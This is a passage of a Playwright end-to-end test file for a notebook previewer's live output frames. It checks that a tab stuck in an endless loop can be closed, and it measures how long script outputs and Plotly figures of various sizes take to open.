    other.goto(new URL(hrefOf(name), server).href).then(async () => {
      await expect(line(other, "# Loop").first()).toBeVisible({ timeout: 20_000 });
      return other.evaluate(() => document.querySelectorAll("#live, iframe.pd-live-frame").length);
    }),
    30_000,
  );
  // the looping tab reloaded: nothing live by itself
  const reloaded = await within(
    page.reload().then(async () => {
      await expect(line(page, "# Loop").first()).toBeVisible({ timeout: 20_000 });
      return page.evaluate(() => document.querySelectorAll("#live, iframe.pd-live-frame").length);
    }),
    30_000,
  );
  // the stuck tab closed (as a person closes it, or the browser's own
  // "page unresponsive" offers)
  const tabClosed = await within(page.close({ runBeforeUnload: false }).then(() => "closed"), 10_000);
  const row = { pageRuns, escape, closed, control, newTab: fresh, reloaded, tabClosed };
  console.log(`${info.project.name}: an endless loop in a live frame: ${JSON.stringify(row)}`);
  info.annotations.push({ type: "endless loop", description: JSON.stringify(row) });
  await within(context.close(), 10_000);
  // what must hold everywhere: the stuck tab can be closed, another tab
  // works, and nothing opens live by itself
  expect(fresh).toBe(0);
  expect(reloaded === "timed out" || reloaded === 0).toBe(true);
  expect(tabClosed).toBe("closed");
});

// ---- measurements (LIVE_MEASURE=1 scripts/e2e tests/live.spec.ts) ----

const measuring = process.env.LIVE_MEASURE !== undefined && process.env.LIVE_MEASURE !== "";

test.describe("measured", () => {
  test.skip(!measuring, "LIVE_MEASURE is not set");
  test.describe.configure({ mode: "serial" });

  /** From the click to the panel's `shown`, in ms (-1: not within 120 s). */
  async function opened(page: Page, click: () => Promise<void>): Promise<number> {
    const t0 = Date.now();
    await click();
    try {
      await expect(page.locator("#live[data-shown], .pd-live-line:has(button)")).toHaveCount(1, { timeout: 120_000 });
      return (await page.locator("#live[data-shown]").count()) === 1 ? Date.now() - t0 : -1;
    } catch {
      return -1;
    }
  }

  test("an output's size, and a figure's, to live", async ({ page, context }, info) => {
    test.setTimeout(1_800_000);
    await answerHosts(context);
    const rows: string[] = [];
    // an output with its own scripts: a table of n rows its script makes
    for (const mb of [1, 4, 8, 15, 32]) {
      const rows_ = Math.round((mb * 1048576) / 40);
      const data = JSON.stringify(Array.from({ length: rows_ }, (_, i) => [i, (i * 0.7071).toFixed(4)]));
      const out = html(`<div id="t">table</div><script>var d = ${data}; var el = document.getElementById("t"); el.textContent = d.length + " rows, last " + d[d.length - 1][1];</script>`);
      const name = `t/${info.project.name}-live-measure/scripts-${mb}.ipynb`;
      writeDoc(name, notebook([md("aa11", `# S ${mb}`), code("bb22", "x", 1, [out])]));
      await open(page, name, `# S ${mb}`);
      await expect(preview(page).locator(".nb-live summary")).toHaveCount(1, { timeout: 60_000 });
      const ms = await opened(page, () => preview(page).locator(".nb-live summary").click());
      const said = await page.locator(".pd-live-line").textContent().catch(() => "");
      rows.push(`scripts ${mb} MB: ${ms} ms${said && ms < 0 ? ` "${said}"` : ""}`);
      console.log(`${info.project.name}: ${rows.at(-1)}`);
      await page.keyboard.press("Escape");
    }
    // a figure of n points, live (plotly.js's own WebGL above 1,000 in
    // plotly express: both)
    for (const n of [10_000, 100_000, 200_000, 350_000]) {
      for (const type of ["scatter", "scattergl"]) {
        let v = 1;
        const fig = { data: [{ type, mode: "lines", x: Array.from({ length: n }, (_, i) => i), y: Array.from({ length: n }, () => (v += Math.sin(v * 12.9898) * 0.5)) }] };
        const name = `t/${info.project.name}-live-measure/fig-${type}-${n}.ipynb`;
        writeDoc(name, notebook([md("aa11", `# F ${type} ${n}`), code("bb22", "x", 1, [figure(fig)])]));
        await open(page, name, `# F ${type} ${n}`);
        const pic = preview(page).locator(".nb-figure img");
        await expect(pic).toHaveCount(1, { timeout: 120_000 });
        const ms = await opened(page, () => pic.click());
        // a hover's answer: the time from a move to the next frame drawn
        rows.push(`figure ${type} ${n} points (${(JSON.stringify(fig).length / 1048576).toFixed(1)} MB): ${ms} ms`);
        console.log(`${info.project.name}: ${rows.at(-1)}`);
        await page.keyboard.press("Escape");
      }
    }
    info.annotations.push({ type: "live by size", description: rows.join("; ") });
    console.log(`${info.project.name}: ${rows.join("\n  ")}`);
  });
});
